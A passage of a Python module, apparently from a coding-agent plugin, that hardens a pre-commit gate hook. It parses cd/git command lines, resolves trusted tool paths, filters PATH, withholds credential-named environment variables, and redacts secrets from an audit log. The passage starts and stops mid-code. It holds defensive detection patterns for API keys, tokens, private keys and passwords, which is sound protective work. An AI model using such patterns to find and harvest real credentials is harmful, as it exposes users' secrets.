    segments: list[list[str | None]] = [[]]
    pos, boundary = 0, True
    while pos < len(text):
        blank = _BLANKS.match(text, pos)
        if blank:
            pos, boundary = blank.end(), True
        elif text.startswith("&&", pos):
            if not segments[-1]:
                return None
            segments.append([])
            pos, boundary = pos + 2, True
        elif not boundary:
            return None  # two tokens with nothing between: `x"$(…)"` is not read
        elif heredoc := _HEREDOC_WORD.match(text, pos):
            segments[-1].append(None)
            pos, boundary = heredoc.end(), False
        elif plain := word.match(text, pos):
            words = shlex.split(plain.group())
            if len(words) != 1 or words[0].startswith("="):  # zsh expands `=cmd`
                return None
            segments[-1].append(words[0])
            pos, boundary = plain.end(), False
        else:
            return None
    return segments if segments[-1] else None


def _cdpath_exempt(target: str) -> bool:
    """Whether bash and zsh ``cd`` to ``target`` without searching ``CDPATH``: an absolute path,
    ``.``, ``..``, or one starting ``./`` or ``../``. ``.github`` is searched like any name."""
    return target.startswith(("/", "./", "../")) or target in (".", "..")


def _literal_dir(word: str | None) -> str | None:
    """A ``cd``/``-C`` argument read as a directory name, or None: an option (``-P``, ``-``), a
    stack index (``+1``), a tilde or the opaque message are refused."""
    if not word or word[0] in "-+~":
        return None
    return word


def _commit_target(command: str, cwd: str) -> str | None:
    """The real path of the one directory every commit/push of ``command`` runs in, or None unless
    the line is ``&&``-joined segments that are each a plain ``cd <dir>``/``pushd <dir>`` or a
    plain ``git [-C <dir>]… add|commit|push …``, and at least one is a commit or push. ``cd`` is
    logical, as the shell's, and each step must be an existing directory (a failing one stops the
    line at its ``&&``, so nothing is misread); ``-C`` is physical, as git ``chdir()``s to it."""
    segments = _plain_segments(command)
    if segments is None:
        return None
    directory, found = cwd, set[str]()
    cdpath = bool(os.environ.get("CDPATH"))
    for words in segments:
        if words[0] in ("cd", "pushd"):
            target = _literal_dir(words[1]) if len(words) == 2 else None
            if target is None or (cdpath and not _cdpath_exempt(target)):
                return None  # with CDPATH set, `cd sub` may go anywhere CDPATH names
            written = os.path.join(directory, target)
            directory = os.path.normpath(written)
            # bash and zsh refuse `cd nowhere/..`, dash does not: both readings must exist
            if not (os.path.isdir(written) and os.path.isdir(directory)):
                return None
            continue
        if words[0] != "git":
            return None
        here, k = directory, 1
        while k < len(words) and words[k] == "-C":
            step = words[k + 1] if k + 1 < len(words) else None
            if step is None or (step and _literal_dir(step) is None):
                return None
            if step:  # `-C ''` is a no-op; git refuses `-C missing/../x`, so each step must exist
                joined = os.path.join(here, step)
                if not os.path.isdir(joined):
                    return None
                here = os.path.realpath(joined)
            k += 2
        if k >= len(words) or words[k] not in _GIT_FOLLOWED:
            return None
        if words[k] != "add":
            found.add(os.path.realpath(here))
    return found.pop() if len(found) == 1 else None


def _git_bytes(git: str, directory: str, deadline: float, *args: str) -> tuple[int, bytes]:
    """``git <args>`` in ``directory`` as ``gate_scope`` reads: its hardening flags, its environment
    allowlist, git by absolute path, within ``deadline``. ``(exit code, raw output)``; a timeout
    raises, which :func:`commit_dir` turns into the start directory."""
    from agentic_forge import gate_scope

    left = deadline - time.monotonic()
    if left <= 0:
        return -1, b""
    env = {name: os.environ[name] for name in gate_scope._READ_ENV if name in os.environ}
    done = subprocess.run(
        [git, *gate_scope._GIT[1:], *args],
        cwd=directory, env={**env, "GIT_NO_LAZY_FETCH": "1"}, stdin=subprocess.DEVNULL,
        stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, timeout=left,
    )  # fmt: skip
    return done.returncode, done.stdout


def _git_read(git: str, directory: str, deadline: float, *args: str) -> tuple[int, list[str]]:
    """:func:`_git_bytes`, its output as lines."""
    code, out = _git_bytes(git, directory, deadline, *args)
    return code, os.fsdecode(out).splitlines()


_GITLINK = b"160000"


def _tracks_a_file_beneath(git: str, top: str, target: str, deadline: float) -> bool:
    """Whether the index holds a regular entry (not a gitlink) strictly beneath ``target``, read
    from ``top`` with ``git --literal-pathspecs ls-files -z -s -- <target>/``. An exit code alone
    is not enough: ``--error-unmatch`` also succeeds when the target itself is an entry, a tracked
    file replaced on disk by a directory, or an uninitialised submodule's gitlink filled with
    content. Literal, since as a glob an untracked `x*` matched a tracked `xa/f`. Any doubt is
    False."""
    code, out = _git_bytes(
        git, top, deadline, "--literal-pathspecs", "ls-files", "-z", "-s", "--", target + os.sep
    )
    if code != 0:
        return False
    rel = os.path.relpath(target, top)
    prefix = "" if rel == os.curdir else rel.replace(os.sep, "/") + "/"
    if out and not out.endswith(b"\0"):
        return False  # cut short
    for record in out.split(b"\0")[:-1]:
        meta, tab, path = record.partition(b"\t")
        fields = meta.split(b" ")
        if not tab or len(fields) != 3 or not path:
            return False  # not the shape `<mode> <sha> <stage>\t<path>`: do not guess
        if fields[0] != _GITLINK and os.fsdecode(path).startswith(prefix):
            return True
    return False


def _work_tree(git: str, directory: str, deadline: float) -> tuple[str, str] | None:
    """The real paths of ``directory``'s work tree top and of its own git directory, or None when it
    is not inside a work tree. A linked worktree, a submodule and a nested repo each have their own
    pair, so equal pairs mean the same work tree."""
    code, lines = _git_read(
        git, directory, deadline,
        "rev-parse", "--is-inside-work-tree", "--show-toplevel", "--absolute-git-dir",
    )  # fmt: skip
    if code != 0 or len(lines) != 3 or lines[0] != "true":
        return None
    return os.path.realpath(lines[1]), os.path.realpath(lines[2])


def commit_dir(command: str, cwd: str) -> str:
    """The directory ``command``'s `git commit`/`git push` acts on, started in ``cwd``: the real
    path after the line's plain ``cd``/``pushd`` steps and git's own ``-C`` (see
    :func:`_commit_target` for the only shape followed).

    ``cwd`` itself in every other case: any other shape, commits in different places, a git
    environment variable in the hook's environment that points git elsewhere, no ``git`` by an
    absolute path, a target outside ``cwd``'s own work tree (another repo, a linked worktree, a
    submodule; checked on the path before any git runs there), one git ignores
    (``node_modules/…``) or one with no regular tracked file beneath it (an extracted archive, a
    tracked file replaced by a directory, a filled gitlink; see :func:`_tracks_a_file_beneath`), a
    timeout or any failure. The gate runs
    the project's own scripts in the result before the user is asked, so a command must not steer
    it into files the session has not been working in. Never raises; reads git only when the line
    names another directory."""
    try:
        from agentic_forge import gate_scope

        target = _commit_target(command, cwd)
        if target is None or target == os.path.realpath(cwd):
            return cwd
        if any(name in os.environ for name in gate_scope._GIT_STEERING):
            return cwd
        git = trusted_program("git")  # never a relative PATH entry, never a `git.cmd`
        if git is None:
            return cwd
        deadline = time.monotonic() + _COMMIT_DIR_BUDGET
        ours = _work_tree(git, cwd, deadline)
        if ours is None or os.path.commonpath([ours[0], target]) != ours[0]:
            return cwd  # no git runs in a target outside the start directory's own top
        if ours != _work_tree(git, target, deadline):
            return cwd
        # --no-index: an ignored `dist/` with one force-added file is still ignored
        ignored, _ = _git_read(
            git, ours[0], deadline, "check-ignore", "--no-index", "-q", "--", target
        )
        if ignored != 1:  # 0 ignored, 128 an error, -1 out of time
            return cwd
        # an untracked tree, a file replaced by a directory, a filled gitlink: not the project's
        return target if _tracks_a_file_beneath(git, ours[0], target, deadline) else cwd
    except Exception:  # noqa: BLE001 — any doubt keeps the start directory, as before ADR 0111
        return cwd


def choose_gate(cwd: Path | str) -> list[str] | None:
    """The fast gate command to run before a commit/push, or None if no gate applies.

    Prefers the repo's own Tier-0 validator (`dev/validate.py`); otherwise the detected stack's
    lint command (by-stack). None means "nothing fast to check" (don't block).
    """
    cwd = Path(cwd)
    if (cwd / "dev" / "validate.py").is_file():
        return ["python", "dev/validate.py"]
    from agentic_forge import stacks

    # `gate_profile`: the cwd's own stack, read as before the monorepo scan and multi-name hints —
    # a commit from a root with no manifest stays ungated however many services sit below it.
    return _gate_argv(stacks.gate_profile(cwd).toolchain.lint)


# The stack lint is a fallback written for a person or a shell; the gate runs it as argv, and a
# richer profile must not make the gate block where it used to pass (ADR 0101: it only narrows).
# So it refuses shell syntax outright. A package is gated only by its own `lint` script, and always
# through `npm run lint`, whatever manager the repo declares: npm runs any package.json script and
# needs no install state, while `yarn`/`pnpm`/`bun run` can fail before the script starts (Yarn
# Berry "doesn't seem to have been installed" in a fresh worktree, a corepack download,
# ERR_PNPM_BAD_PM_VERSION) with exit 1 and a message the fail-open signatures do not know. With no
# `lint` script there is no gate (it used to run `npm run lint`, fail on the missing script and
# fail open), so a declared `eslint .` is never run here. The gate keeps `go vet` where the
# profile names golangci-lint, which checks more than vet and has no narrowing; and it runs no
# tflint, which a Terraform profile names when `.tflint.hcl` exists — Terraform was never gated,
# and tflint may need `tflint --init` (a plugin download) before it can run at all.
_SHELL_SYNTAX = re.compile(r"[;&|<>$`(){}\\\n'\"*?]")
_NPM_LINT = ["npm", "run", "lint"]


def _gate_argv(lint: str | None) -> list[str] | None:
    from agentic_forge import gate_scope, stacks

    if not lint or _SHELL_SYNTAX.search(lint):
        return None
    argv = lint.split()
    if argv[0] in stacks.PACKAGE_MANAGERS:
        return list(_NPM_LINT) if argv[1:] == ["run", "lint"] else None
    if argv[0] == "golangci-lint":
        return list(gate_scope.GO_GATE)
    if argv[0] == "tflint":
        return None
    return argv


# Where a project keeps its OWN tools. The gate used to exec the tool name exactly as the stack
# registry writes it (`ruff check .`), which is only correct when the tool is installed globally —
# and a field host had `ruff` in a service virtualenv and `eslint` in `node_modules/.bin`, never on
# PATH. Fifty of 69 recorded fail-opens were that one FileNotFoundError: the gate did not run for
# two months and nothing said so. Resolve the tool the way the project itself does (ADR 0081).
_LOCAL_BIN_DIRS = ("node_modules/.bin", ".venv/bin", "venv/bin", ".venv/Scripts", "venv/Scripts")

# The gate is a PreToolUse hook: it runs before the user is asked about the commit. A tool directory
# the repository itself ships is not the project's installed tools — an installed venv or
# `node_modules` is never committed — so one git tracks anything in, or that git could not be asked
# about, is skipped: argv[0] is not taken from it and the hook does not put it on the gate's PATH
# (ADR 0115). Outside a checkout nothing is tracked, and the directory is used as ADR 0081 has it.
BIN_DIR_TRACKED = "tracked by git"
BIN_DIR_UNCHECKED = "could not be checked with git"
_BIN_DIR_BUDGET = 2.0  # seconds for all the git reads of one hook run
_NODE_BIN = "node_modules/.bin"


@dataclass(frozen=True)
class BinDirs:
    """The project-local tool directories of one gate run, read once (ADR 0115).

    ``trusted``: the existing directories at the commit's directory and its main repo root, in that
    order, that git tracks nothing in; argv[0] resolution and the gate's ``PATH`` prefix use only
    these. ``skipped``: the other existing ones there, each with :data:`BIN_DIR_TRACKED` or
    :data:`BIN_DIR_UNCHECKED`. ``script_skipped``: every skipped ``node_modules/.bin`` at the
    directory or any parent — the ones a package manager puts on a script's ``PATH`` by itself —
    read only when asked for (``package_script=True``)."""

    trusted: tuple[Path, ...] = ()
    skipped: tuple[tuple[Path, str], ...] = ()
    script_skipped: tuple[tuple[Path, str], ...] = ()


def _in_a_checkout(path: Path) -> bool:
    """Whether a ``.git`` (directory, file or link) sits at ``path`` or above it, as git looks."""
    return any(os.path.lexists(str(p / ".git")) for p in (path, *path.parents))


def _spelled_as_named(base: Path, parts: Sequence[str]) -> bool:
    """Whether each of ``parts``, walked down from ``base``, is listed in its parent with exactly
    that spelling. On a case-insensitive filesystem `.venv/bin` opens a tracked `.VENV/bin`, and
    `svc/.venv/bin` a tracked `SVC/.venv/bin`; `ls-files` of the name as written lists neither."""
    here = base
    for part in parts:
        try:
            if part not in os.listdir(str(here)):
                return False
        except OSError:
            return False
        here = here / part
    return True


def _top(git: str, root: Path, deadline: float, tops: dict[Path, str | None]) -> str | None:
    """The work-tree top of ``root`` as git reports it (asked once per root), or None."""
    if root not in tops:
        try:
            code, lines = _git_read(git, str(root), deadline, "rev-parse", "--show-toplevel")
        except (OSError, ValueError, subprocess.SubprocessError):
            code, lines = -1, []
        tops[root] = lines[0] if code == 0 and len(lines) == 1 and lines[0] else None
    return tops[root]


def _parts_below(
    top: str, root: str, pure: type[PurePath] = Path
) -> tuple[str, ...] | None:
    """The components of ``root`` below the work-tree ``top`` git printed, or None when ``root`` is
    not under it. Compared as paths of the host's flavour (``pure``), not as strings: git on Windows
    prints `C:/x/y` where the hook has `C:\\x\\y`, and a Windows path ignores case. Both sides are
    resolved first where the flavour is the host's, so a linked component on either side matches."""
    top_path, root_path = pure(top), pure(root)
    if pure is Path:
        try:
            top_path, root_path = Path(top).resolve(), Path(root).resolve()
        except (OSError, RuntimeError):
            return None
    try:
        return root_path.relative_to(top_path).parts
    except ValueError:
        return None


def _bin_dir_doubt(
    root: Path, name: str, deadline: float, tops: dict[Path, str | None] | None = None
) -> str:
    """Why the tool directory ``root/name`` is not trusted, or ``""`` when it is.

    Asked of the repo the directory really belongs to: ``git ls-files`` run inside its real path
    (a submodule or a nested repo answers for itself), plus each link on the way from ``root``,
    since git lists a tracked link as an entry and nothing through it. Every component from the
    work-tree top (``git rev-parse --show-toplevel``) down to the directory must be spelled on disk
    exactly as written; outside a checkout, those of ``name``. A name spelled otherwise, any git
    failure, a timeout or no ``git`` by an absolute path is doubt."""
    parts = name.split("/")
    real = (root / name).resolve()
    in_root, in_real = _in_a_checkout(root), _in_a_checkout(real)
    if not in_root and not in_real:
        return "" if _spelled_as_named(root, parts) else BIN_DIR_UNCHECKED
    git = trusted_program("git")  # never a relative PATH entry, never a `git.cmd`
    if git is None:
        return BIN_DIR_UNCHECKED
    if in_root:
        top = _top(git, root, deadline, {} if tops is None else tops)
        below = None if top is None else _parts_below(top, str(root))
        if top is None or below is None or not _spelled_as_named(Path(top), [*below, *parts]):
            return BIN_DIR_UNCHECKED
    elif not _spelled_as_named(root, parts):
        return BIN_DIR_UNCHECKED
    checks = [(real, ".")] if in_real else []
    if in_root:
        links = ["/".join(parts[:i]) for i in range(1, len(parts) + 1)]
        checks += [(root, link) for link in links if (root / link).is_symlink()]
    for where, pathspec in checks:
        try:
            code, out = _git_bytes(
                git, str(where), deadline, "--literal-pathspecs", "ls-files", "-z", "--", pathspec
            )
        except (OSError, ValueError, subprocess.SubprocessError):
            return BIN_DIR_UNCHECKED
        if code != 0:  # 128 an error, -1 out of time
            return BIN_DIR_UNCHECKED
        if out:
            return BIN_DIR_TRACKED
    return ""


def bin_dirs(cwd: Path | str, *, package_script: bool = False) -> BinDirs:
    """The :class:`BinDirs` of ``cwd``, every git read within one 2-second budget and each
    directory asked once. ``package_script``: also read every parent's ``node_modules/.bin``, as
    npm, pnpm and yarn put them all on a script's ``PATH`` themselves."""
    from agentic_forge import diagnostics

    start = Path(cwd).resolve()
    roots = [start]
    try:
        root = diagnostics.main_repo_root(cwd).resolve()
    except Exception:  # noqa: BLE001 — a gate must resolve even outside a checkout
        root = start
    if root not in roots:
        roots.append(root)
    deadline = time.monotonic() + _BIN_DIR_BUDGET
    doubts: dict[Path, str] = {}
    tops: dict[Path, str | None] = {}

    def doubt(where: Path, name: str) -> str:
        if where / name not in doubts:
            doubts[where / name] = _bin_dir_doubt(where, name, deadline, tops)
        return doubts[where / name]

    trusted: list[Path] = []
    skipped: list[tuple[Path, str]] = []
    for r in roots:
        for name in _LOCAL_BIN_DIRS:
            if (r / name).is_dir():
                why = doubt(r, name)
                if why:
                    skipped.append((r / name, why))
                else:
                    trusted.append(r / name)
    script_skipped: list[tuple[Path, str]] = []
    if package_script:
        for parent in (start, *start.parents):
            if (parent / _NODE_BIN).is_dir():
                why = doubt(parent, _NODE_BIN)
                if why:
                    script_skipped.append((parent / _NODE_BIN, why))
    return BinDirs(tuple(trusted), tuple(skipped), tuple(script_skipped))


def gate_bin_dirs(cwd: Path | str) -> list[Path]:
    """Existing, trusted project-local tool directories for ``cwd`` and its main repo root, in that
    order (trusted: git tracks nothing in them, see :func:`bin_dirs`).

    Both levels matter in a monorepo: the commit may happen in a service directory whose venv holds
    the linter, or at the root whose `node_modules/.bin` holds it for every workspace."""
    return list(bin_dirs(cwd).trusted)


# Interpreters whose bare name is not guaranteed to exist. A modern macOS or a Homebrew install has
# `python3` and NO `python` at all, and `choose_gate` writes the validator's interpreter as
# `python`: the plugin's OWN repo recorded 78 fail-opens on `FileNotFoundError: 'python'` — the
# Tier-0 gate silently off for the whole window, on the machine that develops the plugin (ADR 0082).
_TOOL_ALTERNATIVES = {"python": ("python3",)}


def resolve_gate(
    argv: list[str], cwd: Path | str, dirs: BinDirs | None = None, path: str | None = None
) -> list[str]:
    """``argv`` with its executable resolved project-first: a trusted project-local bin (``dirs``,
    else read now), then ``PATH``, then a known alternative name for the same tool (``python`` ->
    ``python3``). What the hook shows; :func:`executable` is what it runs. ``PATH`` is ``path``
    (the gate's, else the hook's), searched as :func:`executable` searches it, so the fallback is
    chosen by the lookup that will run it.

    Project-first is the order npm and a virtualenv already use — the repo's pinned linter beats
    whatever happens to be installed globally. An unresolvable tool is returned unchanged: the
    hook's fail-open path then reports it by name instead of guessing."""
    if not argv:
        return argv
    tool = argv[0]
    if os.sep in tool:  # already a path
        return argv
    for directory in (bin_dirs(cwd) if dirs is None else dirs).trusted:
        candidate = directory / tool
        if candidate.is_file() and os.access(candidate, os.X_OK):
            return [str(candidate), *argv[1:]]
    search = os.environ.get("PATH", "") if path is None else path
    if _find_program(tool, search) is None:
        for alternative in _TOOL_ALTERNATIVES.get(tool, ()):
            if _find_program(alternative, search):
                return [alternative, *argv[1:]]
    return argv  # nothing resolved: the fail-open reports the name the project asked for


_WINDOWS = os.name == "nt"
_SAFE_POSIX_PATH = "/usr/bin:/bin"


def _absolute_path(path: str) -> str:
    """``path`` (a ``PATH`` value) without its empty and relative entries, which name the current
    directory: the gate runs in the repository. On Windows an entry rooted only on the current
    drive (``\\tools``) counts as relative too: it resolves against the drive the cwd is on."""
    return os.pathsep.join(p for p in path.split(os.pathsep) if p and _is_anchored(p))


def _is_anchored(entry: str, nt: bool = os.name == "nt") -> bool:
    """An absolute entry that names its own root. On a real Windows host (``nt``) that also takes a
    drive or UNC prefix: Python 3.9-3.12 call ``\\tools`` absolute, but it resolves against the
    current directory's drive. Judged with ``ntpath`` there, so the rule is testable anywhere."""
    if not nt:
        return os.path.isabs(entry)
    import ntpath

    return ntpath.isabs(entry) and bool(ntpath.splitdrive(entry)[0])


def _safe_default_path() -> str:
    """The ``PATH`` a gate gets when no absolute entry is left: fixed and absolute, never
    ``os.defpath``, whose POSIX value can start with an empty entry (the current directory)."""
    if _WINDOWS:
        return os.path.join(os.environ.get("SystemRoot") or "C:\\Windows", "System32")
    return _SAFE_POSIX_PATH


# On Windows a `.bat`/`.cmd` runs through cmd.exe, which reads `& ^ % ( )` in its arguments, and the
# narrowed gate passes repository file names as arguments: only `.exe`/`.com` are run, except for a
# gate whose whole argv is fixed, with no word from the repository (ADR 0115).
_WINDOWS_BINARIES = (".exe", ".com")
_FIXED_SCRIPT_GATES = (("npm", "run", "lint"),)  # `npm.cmd run lint`


def _program_names(name: str, scripts: bool = False) -> list[str]:
    """The file names ``name`` may have on disk: itself on POSIX; on Windows ``name`` + each
    ``PATHEXT`` extension that may run (`.exe`/`.com`, any with ``scripts``), and the bare name
    first when it already carries one of those."""
    if not _WINDOWS:
        return [name]
    exts = [e for e in os.environ.get("PATHEXT", ".COM;.EXE;.BAT;.CMD").split(";") if e]
    if not scripts:
        exts = [e for e in exts if e.lower() in _WINDOWS_BINARIES]
    has_ext = os.path.splitext(name)[1].lower() in (e.lower() for e in exts)
    return ([name] if has_ext else []) + [name + ext for ext in exts]


def _find_program(name: str, path: str, scripts: bool = False) -> str | None:
    """``name`` looked up by this module in the absolute entries of ``path`` only, as
    :func:`executable` runs it and :func:`resolve_gate` chooses it. Not ``shutil.which``: on Windows
    it searches the current directory first unless the hook's own environment says otherwise."""
    for entry in _absolute_path(path).split(os.pathsep):
        if not entry:
            continue
        for candidate_name in _program_names(name, scripts):
            candidate = os.path.join(entry, candidate_name)
            if os.path.isfile(candidate) and (_WINDOWS or os.access(candidate, os.X_OK)):
                return candidate
    return None


def executable(argv: list[str], path: str) -> list[str]:
    """``argv`` as the gate runs it: a bare argv[0] looked up by :func:`_find_program` in the
    absolute entries of ``path`` (the gate's ``PATH``) and replaced by that absolute path
    (ADR 0115).
    On Windows only an `.exe`/`.com` is run, unless the whole argv is a fixed gate such as
    `npm run lint`. Nothing found: ``FileNotFoundError``, so the run fails open without any process
    started — a bare name is never spawned. A path is returned as is, unless on Windows it names a
    script the rule above refuses."""
    if not argv:
        return argv
    scripts = tuple(argv) in _FIXED_SCRIPT_GATES
    if os.sep in argv[0] or (os.altsep and os.altsep in argv[0]):
        suffix = os.path.splitext(argv[0])[1].lower()
        if _WINDOWS and not scripts and suffix and suffix not in _WINDOWS_BINARIES:
            raise FileNotFoundError(errno.ENOENT, "not an .exe or .com", argv[0])
        return argv
    found = _find_program(argv[0], path, scripts)
    if found is None:
        raise FileNotFoundError(errno.ENOENT, os.strerror(errno.ENOENT), argv[0])
    return [found, *argv[1:]]


def trusted_program(name: str) -> str | None:
    """The absolute path a hook runs ``name`` by, or None: :func:`_find_program` on the hook's own
    ``PATH``, as the gate's program is found — absolute entries only, and on Windows an
    `.exe`/`.com` only. Not ``shutil.which``, which on Windows searches the current directory first
    and may choose a `git.cmd`, whose arguments cmd.exe reads (ADR 0115)."""
    return _find_program(name, _own_path())


def trusted_argv(argv: list[str]) -> list[str]:
    """``argv`` as a hook or a shipped CLI runs it: :func:`executable` on this process's ``PATH``,
    so a bare ``git``/``gh`` becomes the absolute path :func:`trusted_program` finds. Nothing found
    raises ``FileNotFoundError`` before any process starts, as running a missing bare name did."""
    return executable(argv, _own_path())


def _own_path() -> str:
    """This process's ``PATH`` for a trusted lookup; with ``PATH`` unset, the gate's fixed default
    instead, as ``shutil.which`` fell back to its own. A ``PATH`` with only relative entries finds
    nothing: that is the case the lookup exists for."""
    path = os.environ.get("PATH")
    return _safe_default_path() if path is None else path


# Names that carry a credential, as words of an environment variable's name (ADR 0115). A name is
# split on anything not a letter or digit and at camelCase humps, then upper-cased.
_CREDENTIAL_WORDS = frozenset(
    "TOKEN TOKENS SECRET SECRETS PASSWORD PASSWORDS PASSWD CREDENTIAL CREDENTIALS AUTH APIKEY PAT"
    " PASS DSN".split()
)
_CREDENTIAL_SUFFIXES = ("TOKEN", "SECRET", "PASSWORD", "PASSWD")  # PGPASSWORD, GITHUBTOKEN
_CREDENTIAL_PAIRS = frozenset({("API", "KEY"), ("PRIVATE", "KEY"), ("ACCESS", "KEY"),
                               ("SESSION", "KEY")})  # fmt: skip
_CREDENTIAL_NAMES = frozenset({"KRB5CCNAME"})  # a Kerberos ticket cache
_CAMEL_HUMP = re.compile(r"(?<=[a-z])(?=[A-Z])|(?<=[A-Za-z0-9])(?=[A-Z][a-z])")
_NAME_WORDS = re.compile(r"[^A-Z0-9]+")


def looks_like_credential(name: str) -> bool:
    """Whether the environment variable ``name`` looks like it holds a credential.

    Its words — split on anything but letters and digits and at camelCase humps (`authToken`,
    `APIKey`), then upper-cased — are read. A credential when: a word is TOKEN(S), SECRET(S),
    PASSWORD(S), PASSWD, CREDENTIAL(S), AUTH, APIKEY, PAT, PASS or DSN; a word ends in TOKEN,
    SECRET, PASSWORD or PASSWD (`PGPASSWORD`); a word is PWD in a name of two or more words
    (`MYSQL_PWD`; `PWD` alone is the working directory); the last of two or more words is KEY or
    KEYS (`OPENAI_KEY`); two adjacent words are API KEY, PRIVATE KEY, ACCESS KEY or SESSION KEY;
    the name starts with AWS_SECRET; or it is KRB5CCNAME.

    Whole words only: ``GIT_AUTHOR_NAME``, ``OAUTHLIB_INSECURE_TRANSPORT`` and
    ``TOKENIZERS_PARALLELISM`` are kept."""
    upper = name.upper()
    if upper.startswith("AWS_SECRET") or upper in _CREDENTIAL_NAMES:
        return True
    words = [word for word in _NAME_WORDS.split(_CAMEL_HUMP.sub("_", name).upper()) if word]
    several = len(words) > 1
    return (
        any(word in _CREDENTIAL_WORDS or word.endswith(_CREDENTIAL_SUFFIXES) for word in words)
        or (several and ("PWD" in words or words[-1] in ("KEY", "KEYS")))
        or any(
            pair in _CREDENTIAL_PAIRS
            for pair in zip(words, words[1:])  # noqa: B905 (no `strict=` on 3.9)
        )
    )


def withheld_names(env: dict[str, str] | None = None) -> list[str]:
    """The names (never the values) :func:`gate_env` leaves out of ``env`` (the hook's environment
    by default), sorted: what a gate that failed for want of a credential did not get."""
    source = os.environ if env is None else env
    return sorted(name for name in source if looks_like_credential(name))


# What a tool prints when it could not authenticate: the case where a withheld variable, not the
# code, may be why the gate failed (ADR 0115). An HTTP status counts only beside a word that marks
# it as one, so a lint finding at line 401 does not.
_AUTH_FAILURE = re.compile(
    r"(?i)\bcode\s+E40[13]\b|\bENEEDAUTH\b|could not read Username|Permission denied \(publickey"
    r"|terminal prompts disabled|authentication (?:failed|required)|\b401 Unauthorized\b"
    r"|\b403 Forbidden\b|\bHTTP(?:/\d(?:\.\d)?)?\s+40[13]\b"
)


def looks_like_auth_failure(output: str) -> bool:
    """Whether a gate's ``output`` reads like an authentication or access failure, by phrases a
    rule id or a path does not hold: npm's `code E401`/`code E403` and `ENEEDAUTH`, `HTTP 401`,
    `401 Unauthorized`, `403 Forbidden`, "authentication failed/required", git's "could not read
    Username" and "terminal prompts disabled", ssh's "Permission denied (publickey)". Not ruff's
    `E401` rule, and not a path such as `app/authentication/views.py`."""
    return bool(_AUTH_FAILURE.search(output))


def gate_env(
    cwd: Path | str, env: dict[str, str] | None = None, dirs: BinDirs | None = None
) -> dict[str, str]:
    """The environment for a gate subprocess: no credential-named variables, and the trusted
    project-local bin dirs (``dirs``, else read now) prepended to ``PATH``.

    Resolving argv[0] is not enough: `npm run lint` runs a package script that invokes `eslint`
    itself, and the field case was exactly that — `node_modules/.bin/eslint` existed one directory
    away from the worktree the gate ran in. The gate runs before the user is asked about the
    commit, so a variable :func:`looks_like_credential` is dropped (ADR 0115). That can make a gate
    that needs one fail, or block; the hook names :func:`withheld_names` when it blocks. ``PATH``
    keeps only absolute entries (a fixed safe default when none is left, never empty), and on
    Windows ``NoDefaultCurrentDirectoryInExePath`` is set, so no lookup of the gate's falls back to
    the repository it runs in."""
    source = os.environ if env is None else env
    base = {name: value for name, value in source.items() if not looks_like_credential(name)}
    found = [str(d) for d in (bin_dirs(cwd) if dirs is None else dirs).trusted]
    rest = _absolute_path(base.get("PATH", "")) or _safe_default_path()
    base["PATH"] = os.pathsep.join([*found, rest])
    if _WINDOWS:
        base["NoDefaultCurrentDirectoryInExePath"] = "1"
    return base


# --- logging: redacted audit record ------------------------------------------

_SECRETS = [
    # Prefixed API keys/tokens. Anthropic/OpenAI prefixes are matched explicitly (their bodies hold
    # internal hyphens, e.g. sk-ant-api03-…); the bare sk- form requires a hyphen-free run so an
    # ordinary hyphenated arg like `sk-region-us-east-1` is not blanked. Highest-value leak: this is
    # Anthropic's own tooling writing to an on-disk audit log.
    re.compile(r"\bsk-ant-[A-Za-z0-9_-]{16,}"),  # Anthropic
    re.compile(r"\bsk-proj-[A-Za-z0-9_-]{16,}"),  # OpenAI project
    re.compile(r"\bsk-[A-Za-z0-9]{20,}\b"),  # bare OpenAI (no internal hyphens)
    re.compile(r"\b[sr]k_(?:live|test)_[A-Za-z0-9]{16,}\b"),  # Stripe secret + restricted keys
    re.compile(r"\bgh[opsru]_[A-Za-z0-9]{20,}\b"),  # GitHub tokens (ghp/gho/ghs/ghr/ghu)
    re.compile(r"\bgithub_pat_[A-Za-z0-9_]{20,}\b"),  # GitHub fine-grained PAT
    re.compile(r"\bglpat-[A-Za-z0-9_\-]{16,}\b"),  # GitLab PAT
    re.compile(r"\bAKIA[0-9A-Z]{16}\b"),  # AWS access-key id
    re.compile(r"\bAIza[0-9A-Za-z_\-]{35}\b"),  # Google API key
    re.compile(r"\bxox[baprs]-[A-Za-z0-9-]{10,}\b"),  # Slack
    re.compile(r"\beyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}"),  # JWT
    # END is optional, to the end of the text: a key cut off by a cap or a pipe is still a key.
    re.compile(r"-----BEGIN[^-]*PRIVATE KEY-----[\s\S]*?(?:-----END[^-]*-----|\Z)"),
    re.compile(r"(?<=://)[^/\s:@]+:[^/\s@]+(?=@)"),  # user:password in a URL
    re.compile(r"(?i)\bauthorization\b\s*:\s*\S+(\s+\S{4,})?"),
    re.compile(r"(?i)\bBearer\s+[A-Za-z0-9._\-]{16,}"),
    # key=value / key: value assignments. No leading \b on the keyword so AWS_SECRET_ACCESS_KEY
    # (underscore-joined, no word boundary before "secret") is still caught. A quoted key, as in
    # JSON or a dict, needs a quoted value, so `{"token": token_value}` in ordinary code stays
    # readable. A quote may be escaped, as JSON inside a shell command's string has it.
    # The names cover the `*_PWD` and `*_CRED…` spellings ops scripts use (`DB_PWD=…`,
    # `X_CREDENTIAL=…`) and a private key's own name; a field report found both in clear.
    re.compile(
        r"(?i)(api[_-]?key|private[_-]?key|secret\w{0,64}|access[_-]?key|token|password|passwd"
        r"|pwd|cred\w{0,32})"
        r"(?:\s*[:=]\s*(?:\\?['\"])?|\\?['\"]\s*[:=]\s*\\?['\"])[^\s'\"]{6,}"
    ),
]

# A secret passed as a separate argument: the flag stays readable, its value goes. The value is
# one whole shell word — quoted parts (spaces and escapes included), backslash escapes and bare
# runs glued together, as the shell joins `'a'b"c"` into one argument — so no tail of it survives.
# The `=` form of the same flags is already caught by the assignment rule above.
_SHELL_WORD = r"(?:'[^']*'|\"(?:\\[\s\S]|[^\"\\])*\"|\\[\s\S]|[^\s'\"\\;&|])+"
_SECRET_ARGS = [
    re.compile(
        r"(?i)((?<![\w-])--(?:password|passwd|pwd|token|secret|api-key|client-secret"
        rf"|access-key|secret-key)\s+)(?!-){_SHELL_WORD}"
    ),
    # sshpass: its own options come first, some with an operand (-P prompt, -f file, -d fd), and
    # the password is `-p <value>` or attached `-p<value>`.
    # sshpass always takes the word after `-p` as the password, a leading `-` included.
    re.compile(
